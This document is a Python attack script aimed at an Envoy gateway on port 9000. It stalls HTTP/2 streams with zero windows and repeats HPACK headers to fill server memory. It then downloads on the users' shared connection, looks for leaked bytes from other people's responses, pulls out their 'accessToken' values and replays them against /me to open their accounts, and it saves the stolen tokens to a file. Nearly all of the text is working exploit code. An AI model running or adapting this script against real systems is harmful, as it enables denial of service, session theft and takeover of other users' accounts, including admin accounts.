# ONE anonymous client, only the gateway's public port, 9000. No login, no upload.
# The gateway (Envoy) runs several workers; each worker has its own connections to the server. The client keeps the server full through ONE worker and downloads through ANOTHER, where the ordinary users' answers travel beside its own.
#  1 hold : asks for a public 1.44 MB list on HTTP/2 streams with a window of 0. The gateway takes 64 KB of each answer, the server keeps the rest in memory.
#  2 edge : then short lists (72 KB) asked for with one 4 KB header that later requests name again in one byte: 57 KB of text a request in the server's memory, outside its block pool. One after the other until one is refused, then slowly on.
#  3 ordinary downloads of a short list on the users' connection.
#  4 looks for foreign bytes in ITS OWN 200 answers and uses the tokens found there.
import ssl,asyncio,os,struct,time,re,json,random,collections; from hpack import Decoder
E=os.environ.get; SECS=float(E('SECS','60')); PORT=int(E('PORT','9000')); T0=int(E('T0','130')); DL=int(E('DL','1')); REFS=int(E('REFS','7')); FN=int(E('FN','4000')); HP=int(E('HP','0')); LO=int(E('LO','300')); HI=int(E('HI','3600')); CU=int(E('CU','12000')); CP2=[float(E('CP','.3'))]; FS=float(E('FS','.3'))
t0=time.time(); sent=0; st=collections.Counter(); found=[]; odd=[]; sizes=[]; log=[]; tasks=set(); conns=collections.Counter(); GOOD=b''.join(b'item%06d public\n'%i for i in range(80000)); now=lambda: round(time.time()-t0,1)
def fr(t,f,s,p=b''): return struct.pack('>I',len(p))[1:]+bytes([t,f])+struct.pack('>I',s)+p
class H:                                    # an HTTP/2 connection to the gateway that does not read bodies
    async def open(s):
        c=None
        if HP: c=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE; c.set_alpn_protocols(['h2'])
        s.r,s.w=await asyncio.wait_for(asyncio.open_connection('127.0.0.1',HP or PORT,ssl=c),8); s.n=1; s.live={}; s.fine=set(); s.tab=False; s.res={}; s.dead=False; s.d=Decoder()
        s.put(b'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n'+fr(4,0,0,struct.pack('>HIHI',4,0,1,0))); s.t=asyncio.create_task(s.read()); return s
    def put(s,b):
        global sent
        sent+=len(b); s.w.write(b)
    def get(s,n,win=0):                     # the request is left open (no END_STREAM): the gateway's timer for the whole answer starts only when the request is complete
        i=s.n; s.n+=2; p=b'/catalogue?take=%d'%n; s.put(fr(1,5 if HP else 4,i,b'\x82'+(b'\x87' if HP else b'\x86')+b'\x04'+bytes([len(p)])+p+b'\x01\x01g')+(fr(8,0,i,struct.pack('>I',win)) if win else b'')); s.live[i]=n; return i
    def absorb(s):                          # a COMPLETE request for the long answer. The gateway takes it all in but cannot pass it on; the part above its 1 MB buffer mark counts against the connection's window until that is used up
        i=s.n; s.n+=2; p=b'/catalogue?take=80000'; s.put(fr(1,5,i,b'\x82\x86\x04'+bytes([len(p)])+p+b'\x01\x01g')); s.live[i]=79999; return i
    def hdr(s,n):                           # as get, plus REFS mentions of one 4,063-byte header kept in the HPACK table
        i=s.n; s.n+=2; p=b'/catalogue?take=%d'%n; h=b'\x82\x86\x04'+bytes([len(p)])+p+b'\x01\x01g'
        if not s.tab: h+=b'\x40\x01x\x7f'+bytes([(4063-127)&127|128,(4063-127)>>7])+b'a'*4063; s.tab=True; h+=b'\xbe'*(REFS-1)
        else: h+=b'\xbe'*REFS
        s.put(fr(1,4,i,h)); s.live[i]=n; s.fine.add(i); return i
    def drop(s,i): s.live.pop(i,None); s.put(fr(3,0,i,struct.pack('>I',8)))
    async def wait(s,i,to):
        e=time.time()+to
        while time.time()<e and i not in s.res and not s.dead: await asyncio.sleep(.02)
        return s.res.get(i)
    async def read(s):
        try:
            while True:
                h=await s.r.readexactly(9); L=int.from_bytes(h[:3],'big'); t,f=h[3],h[4]; i=int.from_bytes(h[5:],'big')&0x7fffffff; p=await s.r.readexactly(L)
                if t==4 and not f&1: s.put(fr(4,1,0))
                if t==1: c=dict(s.d.decode(p[5:] if f&32 else p)).get(':status'); st['held '+str(c)]+=1; s.res[i]=c
                if t==0 and L: s.res[i]='body'
                if t==3: st['held rst']+=1; s.res.setdefault(i,'rst')
                if t==3 or f&1 and t<2 or t==1 and c!='200': s.live.pop(i,None)
        except Exception as e: pass
        s.dead=True; s.live.clear(); s.w.close()
class K:                                    # an HTTP/1.1 keep-alive connection to the gateway
    async def open(k): k.r,k.w=await asyncio.wait_for(asyncio.open_connection('127.0.0.1',PORT),5); return k
    async def get(k,path,extra='',to=8):    # -> status, body as far as it came, whole?
        global sent
        q=f'GET {path} HTTP/1.1\r\nHost: x\r\n{extra}\r\n'.encode(); sent+=len(q); k.w.write(q); e=time.time()+to; h=await asyncio.wait_for(k.r.readuntil(b'\r\n\r\n'),to); m=re.search(rb'content-length: (\d+)',h.lower()); n=int(m.group(1)) if m else 0; b=bytearray(); x=re.search(rb'x-conn: (\S+)',h.lower()); x and conns.update([x.group(1).decode()])
        if not m:                               # chunked
            while (n:=int(await asyncio.wait_for(k.r.readline(),to),16)): b+=await asyncio.wait_for(k.r.readexactly(n),to); await k.r.readline()
            return int(h[9:12]),bytes(b),True
        try:
            while len(b)<n:
                d=await asyncio.wait_for(k.r.read(min(1<<18,n-len(b))),max(.1,e-time.time()))
                if not d: break
                b+=d
        except (asyncio.TimeoutError,OSError): pass
        return int(h[9:12]),bytes(b),len(b)==n
hs=[]; spare=[]; busy=0; quiet=asyncio.Event(); quiet.set(); ready=asyncio.Event(); size=6000.0; hist=[]; want_more=False
total=lambda: sum(sum(x.live.values()) for x in hs)
async def sort_connections():               # which worker is a connection on? The first connection's 40 held answers have used up the window of its worker's connection to the server. A one-line answer that hangs: same worker
    if HP:                                  # set-up B: the same server also has a public HTTPS port; the pressure goes there, everything else through the gateway
        for _ in range(4): hs.append(await H().open())
        for _ in range(20): spare.append(await K().open())
        return
    x=await H().open(); hs.append(x); [(x.absorb() if ABS else x.get(80000)) for _ in range(ABS or 40)]; cnt[0]=ABS; await asyncio.sleep(4 if ABS else 2)
    async def h2one():
        y=await H().open(); i=y.get(1,1000); r=await y.wait(i,1.5)
        for _ in range(20):
            if y.res.get(i)!='200': break
            await asyncio.sleep(.05)
        if y.res.get(i)=='body': y.w.close(); return
        y.drop(i); hs.append(y)
    async def h1one():
        k=await K().open()
        try: await k.get('/catalogue?take=1',to=1.5); spare.append(k)
        except Exception: k.w.close()
    await asyncio.gather(*[h2one() for _ in range(int(E('HC','22')))],*[h1one() for _ in range(40)],return_exceptions=True); log.append(('sorted',now(),'fill connections',len(hs),'download connections',len(spare)))
async def free():
    for x in hs:
        if not x.dead and len(x.live)<95: return x
    return None
async def filler_b():                       # set-up B. Two or three connections hold the long answers; the last small steps sit on connections of their own, a few on each, because a connection that is refused something can be lost with all it holds
    bigc=[]; crc=[]; PER=int(E('PER','8'))
    async def pings():
        while True:
            for x in bigc+crc:
                if not x.dead: x.put(fr(6,0,0,b'12345678'))
            await asyncio.sleep(3)
    asyncio.create_task(pings()); pause=CP2[0]
    while time.time()-t0<SECS:
        try:
            if sum(x.dead for x in bigc): st['big connection lost']+=1; bigc[:]=[x for x in bigc if not x.dead]
            crc[:]=[x for x in crc if not x.dead]; hs[:]=bigc+crc; n=sum(len(x.live) for x in bigc)
            if n<T0 and time.time()-last_bad[0]>.5:
                x=next((x for x in bigc if len(x.live)<60),None)
                if not x: x=await H().open(); bigc.append(x)
                [x.get(80000) for _ in range(min(10,60-len(x.live),T0-n))]; await asyncio.sleep(.15)
                if n<T0-10: continue
            x=next((x for x in crc if len(x.live)<PER),None)
            if not x: x=await H().open(); crc.append(x)
            i=x.get(CU); c=await x.wait(i,2); st['creep']+=1; st['creep most']=max(st['creep most'],sum(len(x.live) for x in crc))
            if c!='200':
                st['creep refused']+=1; last_bad[0]=time.time()
                if not ready.is_set(): ready.set(); log.append(('edge',now(),'sent',sent,'held MB',round(total()*18/1e6)))
                await asyncio.sleep(float(E('FP','.3')))
            else: await asyncio.sleep(CP2[0])
        except Exception as e: st['fill '+type(e).__name__]+=1; last_bad[0]=time.time(); await asyncio.sleep(.3); ready.set() if n>=T0-10 else 0
last_bad=[0]; cnt=[0]; ABS=int(E('ABS','0')); RC=E('RC')=='1'; level=[2.0]; LU=float(E('LU','.1')); SZCAP=int(E('SZCAP','80000'))
async def filler():
    global want_more,size
    while time.time()-t0<SECS:
        try:
            await sort_connections(); k=0; refused=0
            asyncio.create_task(alive(hs[0])); pause=0; big=0
            while time.time()-t0<SECS:
                if hs[0].dead: break
                x=await free()
                if not x: log.append(('no slot',now())); break
                bigs=sum(1 for x_ in hs for n in x_.live.values() if n==80000); fines=sum(len(x_.fine&x_.live.keys()) for x_ in hs)
                if E('ABS') and bigs<T0 and x and 0: pass
                if bigs<T0 and (not ready.is_set() and not st['creep refused'] or bigs<T0-8): 
                    for _ in range(min(5,95-len(x.live),T0-bigs)):
                        cnt[0]+=1
                        if ABS and (cnt[0]-1)%100<ABS: x.absorb()
                        else: x.get(80000)
                    await asyncio.sleep(.2); continue
                if E('NOFINE','1')=='1':
                    if (HP or E('EDGE1')) and not ready.is_set() and not st['creep refused']: pass     # set-up B: no download before the server has refused something, so that its other port's block pool is still small
                    elif not ready.is_set():
                        for _ in range(0 if HP else (-T0)%100+int(E('PRE','18'))):      # answers just longer than the gateway's window: they use up the window of the last connection of this worker, so later held answers send nothing and only stay in memory
                            y=await free(); y.get(3700)
                        await asyncio.sleep(1); ready.set(); log.append(('full enough',now(),'sent',sent,'big',bigs))
                    st['big most']=max(st['big most'],bigs); i=x.get(CU); c=await x.wait(i,2)     # creep on
                    if c=='200': st['creep']+=1; st['creep most']=max(st['creep most'],sum(1 for y in hs for n in y.live.values() if n==CU)); await asyncio.sleep(CP2[0])
                    else: st['creep refused']+=1; CP2[0]=float(E('CP2','1.5')); await asyncio.sleep(CP2[0])
                    continue
                if time.time()<pause: await asyncio.sleep(.05); continue
                i=x.hdr(FN); st['fine asked']+=1
                if not ready.is_set() and fines<int(E('F0','0')): await asyncio.sleep(.02); continue
                c=await x.wait(i,2)
                if c!='200':
                    st['fine refused']+=1; pause=time.time()+float(E('FP','1'))
                    if not ready.is_set(): log.append(('edge',now(),'sent',sent,'big',bigs,'fine',fines)); ready.set()
                elif ready.is_set(): await asyncio.sleep(FS)
                st['fine most']=max(st['fine most'],fines); st['big most']=max(st['big most'],bigs)
            log.append(('start over',now(),sent)); st['first worker connection lost']+=hs[0].dead
        except Exception as e: st['fill '+type(e).__name__]+=1
        ready.clear(); st['started over']+=1
        for x in hs: x.w.close(); x.dead=True
        for k_ in spare: k_.w.close()
        hs.clear(); spare.clear(); await asyncio.sleep(1.5)
async def alive(first):                     # one body byte a stream every 9 s: the gateway's idle timer. Not while a download is under way
    while time.time()-t0<SECS and not first.dead:
        if HP:
            await asyncio.sleep(3)
            for x in hs:
                if not x.dead: x.put(fr(6,0,0,b'12345678'))
            continue
        await asyncio.sleep(9); quiet.clear(); e=time.time()+2
        while busy and time.time()<e: await asyncio.sleep(.02)
        for x in hs:
            if not x.dead: x.put(b''.join(fr(0,0,i,b' ') for i,n in x.live.items() if n!=79999))
        await asyncio.sleep(.2); quiet.set()
async def use(tok,t):
    for _ in range(15):
        try:
            s,b,w=await (await K().open()).get('/me',f'Authorization: Bearer {tok}\r\n',4)
            if s==200 and w: u=json.loads(b); found.append((t,u['user'],u['admin'],now(),tok)); st['tokens that opened the account']+=1; return
            if s==401: st['token 401']+=1; return
        except Exception: pass
        await asyncio.sleep(1)
    st['token unused']+=1
async def down(j0=0):
    mine=float(E('S0','600'))*(1+(0 if RC else j0)*.5); UP=float(E('UP','1.05')); DN=float(E('DN','.97'))
    global size,busy,want_more
    while time.time()-t0<SECS:
        await ready.wait(); await quiet.wait()
        if HP and len(spare)<4:
            try: spare.append(await K().open())
            except Exception: pass
        if not spare: await asyncio.sleep(.2); st['no download connection']+=1; continue
        if RC and j0>=level[0]: await asyncio.sleep(.1); continue
        k=spare.pop(0); n=int(min(80000,max(300,mine))) if E('RAMP','1')=='1' else random.randint(LO,HI); g=GOOD[:18*n]; r='bad'; busy+=1; keep=False
        try:
            s,v,whole=await k.get('/catalogue?take=%d'%n); keep=whole
            if s==200:
                if v==g: r='ok'
                st['downloads ok' if v==g else 'downloads not whole']+=1; j=next((i for i in range(0,len(v),4096) if v[i:i+4096]!=g[i:i+4096][:len(v[i:i+4096])]),-1)
                if j>=0:
                    while v[j:j+1]==g[j:j+1]: j+=1
                    f=v[j:]; st['answers with foreign bytes']+=1; m=re.findall(rb'"accessToken":"([\w-]+)"',f); pg=set(re.findall(rb'"user":"([^"]+)"',f)); st['tokens']+=len(m); st['private pages']+=len(pg); odd.append((now(),n,j,len(f),len(m),sorted(x.decode() for x in pg)[:6],f[:24].hex()))
                    if E('RAW'): open(E('RAW')+f'-{len(odd)}.bin','wb').write(v)
                    for x in m: q=asyncio.create_task(use(x.decode(),now())); tasks.add(q)
            else: st['downloads %d'%s]+=1
        except Exception as e: st['downloads '+type(e).__name__]+=1
        busy-=1
        if keep: spare.append(k)
        else: k.w.close()
        sizes.append(n if r=='ok' else -n); mine=min(SZCAP,mine*(UP if r=='ok' else DN)); level[0]=max(2,min(DL,level[0]+(LU if r=='ok' else -LU))); st['level most']=max(st['level most'],int(level[0])); await asyncio.sleep(float(E('GAP','.05')))
async def main():
    l=[asyncio.create_task(filler_b() if HP else filler())]+[asyncio.create_task(down(j)) for j in range(DL)] if not E('NOFILL') else [asyncio.create_task(down()) for _ in range(DL)]
    if E('NOFILL'): ready.set(); spare.extend([await K().open() for _ in range(40)])
    while time.time()-t0<SECS and not (tasks and E('STOP','1')=='1'): await asyncio.sleep(.1)
    st['seconds']=now(); st['held at the end']=sum(len(x.live) for x in hs); l[0].cancel(); [x.w.close() for x in hs]; await asyncio.sleep(1)
    if tasks: await asyncio.wait(tasks,timeout=45)
    for x in l: x.cancel()
asyncio.run(main())
print('ATK',json.dumps(dict(sent=sent,st=dict(st),users=sorted({f[1] for f in found}),odd=odd[:12],conns=conns.most_common(8),log=log[:14],sizes=sizes[-40:]))); json.dump(found,open(E('OUT','/tmp/tok.json'),'w'))
